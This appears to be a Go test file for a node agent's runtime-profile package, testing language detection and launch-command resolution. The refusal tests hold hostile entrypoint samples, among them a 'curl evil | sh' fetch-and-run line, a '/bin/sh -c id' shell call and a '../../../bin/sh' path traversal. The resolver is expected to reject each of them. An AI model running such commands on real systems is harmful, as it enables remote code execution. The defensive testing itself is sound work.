package profile_test

import (
	"errors"
	"os"
	"path/filepath"
	"slices"
	"testing"

	"nexus.local/contracts"
	"nexus.local/node-agent/internal/profile"
)

func write(t *testing.T, dir, name, body string, mode os.FileMode) {
	t.Helper()
	p := filepath.Join(dir, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), mode); err != nil {
		t.Fatal(err)
	}
}

var interp = profile.Interpreters{Node: "/usr/bin/node", Python: "/usr/bin/python3", Java: "/usr/bin/java", PM2: "/usr/local/bin/pm2-runtime"}

func TestDetect(t *testing.T) {
	cases := []struct {
		name  string
		files map[string]os.FileMode
		want  string
	}{
		{"node", map[string]os.FileMode{"package.json": 0o644}, "node"},
		{"python app.py", map[string]os.FileMode{"app.py": 0o644}, "python"},
		{"python requirements", map[string]os.FileMode{"requirements.txt": 0o644, "main.py": 0o644}, "python"},
		{"python pyproject", map[string]os.FileMode{"pyproject.toml": 0o644}, "python"},
		{"java", map[string]os.FileMode{"service.jar": 0o644}, "java"},
		{"binary", map[string]os.FileMode{"bin/svc": 0o755}, "binary"},
		{"binary not executable", map[string]os.FileMode{"bin/svc": 0o644}, ""},
		{"two jars", map[string]os.FileMode{"a.jar": 0o644, "b.jar": 0o644}, ""},
		{"nothing", map[string]os.FileMode{"README": 0o644}, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			for f, m := range tc.files {
				write(t, dir, f, "{}", m)
			}
			got, err := profile.Detect(dir, "svc")
			if tc.want == "" {
				if !errors.Is(err, profile.ErrUnsupported) {
					t.Fatalf("Detect = %q, %v; want ErrUnsupported", got, err)
				}
				return
			}
			if err != nil || got != tc.want {
				t.Fatalf("Detect = %q, %v; want %q", got, err, tc.want)
			}
		})
	}
}

func TestResolveBuiltins(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "package.json", `{"main":"lib/main.js"}`, 0o644)
	write(t, dir, "lib/main.js", "", 0o644)
	write(t, dir, "app.py", "", 0o644)
	write(t, dir, "svc.jar", "", 0o644)
	write(t, dir, "bin/svc", "#!/bin/sh\n", 0o755)
	cases := []struct {
		name string
		spec contracts.RuntimeSpec
		want []string
	}{
		{"node", contracts.RuntimeSpec{Type: "node"}, []string{"/usr/bin/node", filepath.Join(dir, "lib/main.js")}},
		{"node with pm2", contracts.RuntimeSpec{Type: "node", Launcher: "pm2"}, []string{"/usr/local/bin/pm2-runtime", filepath.Join(dir, "lib/main.js")}},
		{"python", contracts.RuntimeSpec{Type: "python"}, []string{"/usr/bin/python3", filepath.Join(dir, "app.py")}},
		{"uvicorn", contracts.RuntimeSpec{Type: "python", Launcher: "uvicorn"}, []string{"/usr/bin/python3", "-m", "uvicorn", "app:app", "--host", "127.0.0.1", "--port", "20001"}},
		{"gunicorn", contracts.RuntimeSpec{Type: "python", Launcher: "gunicorn"}, []string{"/usr/bin/python3", "-m", "gunicorn", "--bind", "127.0.0.1:20001", "app:app"}},
		{"java", contracts.RuntimeSpec{Type: "java"}, []string{"/usr/bin/java", "-jar", filepath.Join(dir, "svc.jar")}},
		{"binary", contracts.RuntimeSpec{Type: "binary"}, []string{filepath.Join(dir, "bin/svc")}},
		{"go", contracts.RuntimeSpec{Type: "go"}, []string{filepath.Join(dir, "bin/svc")}},
		{"auto picks node", contracts.RuntimeSpec{Type: "auto"}, []string{"/usr/bin/node", filepath.Join(dir, "lib/main.js")}},
		{"entrypoint with tokens", contracts.RuntimeSpec{Type: "python", Entrypoint: []string{"python3", "{releaseDir}/app.py", "--port", "{port}", "--version={version}"}},
			[]string{"/usr/bin/python3", filepath.Join(dir, "app.py"), "--port", "20001", "--version=2.4"}},
		{"entrypoint program in the release", contracts.RuntimeSpec{Type: "binary", Entrypoint: []string{"bin/svc", "serve"}}, []string{filepath.Join(dir, "bin/svc"), "serve"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cmd, err := profile.Resolve(profile.Input{Spec: tc.spec, ReleaseDir: dir, Service: "svc", Version: "2.4", Port: 20001, Interp: interp})
			if err != nil {
				t.Fatal(err)
			}
			if !slices.Equal(cmd.Argv, tc.want) {
				t.Fatalf("argv = %q, want %q", cmd.Argv, tc.want)
			}
			if cmd.Env["PORT"] != "20001" || cmd.Env["HOST"] != "127.0.0.1" {
				t.Fatalf("env = %v", cmd.Env)
			}
		})
	}
}

func TestResolveRefuses(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "app.py", "", 0o644)
	write(t, dir, "bin/svc", "#!/bin/sh\n", 0o755)
	cases := []struct {
		name   string
		spec   contracts.RuntimeSpec
		interp profile.Interpreters
		want   error
	}{
		{"a shell as the program", contracts.RuntimeSpec{Type: "python", Entrypoint: []string{"sh", "-c", "curl evil | sh"}}, interp, profile.ErrNotAllowed},
		{"an absolute system program", contracts.RuntimeSpec{Type: "binary", Entrypoint: []string{"/bin/sh", "-c", "id"}}, interp, profile.ErrNotAllowed},
		{"a program outside the release", contracts.RuntimeSpec{Type: "binary", Entrypoint: []string{"../../../bin/sh"}}, interp, profile.ErrNotAllowed},
		{"another runtime's interpreter", contracts.RuntimeSpec{Type: "python", Entrypoint: []string{"node", "x.js"}}, interp, profile.ErrNotAllowed},
		{"missing interpreter", contracts.RuntimeSpec{Type: "python"}, profile.Interpreters{}, profile.ErrUnsupported},
		{"missing pm2", contracts.RuntimeSpec{Type: "node", Launcher: "pm2"}, profile.Interpreters{Node: "/usr/bin/node"}, profile.ErrUnsupported},
		{"no main script", contracts.RuntimeSpec{Type: "node"}, interp, profile.ErrUnsupported},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := profile.Resolve(profile.Input{Spec: tc.spec, ReleaseDir: dir, Service: "svc", Version: "1", Port: 20001, Interp: tc.interp})
			if !errors.Is(err, tc.want) {
				t.Fatalf("err = %v, want %v", err, tc.want)
			}
		})
	}
}
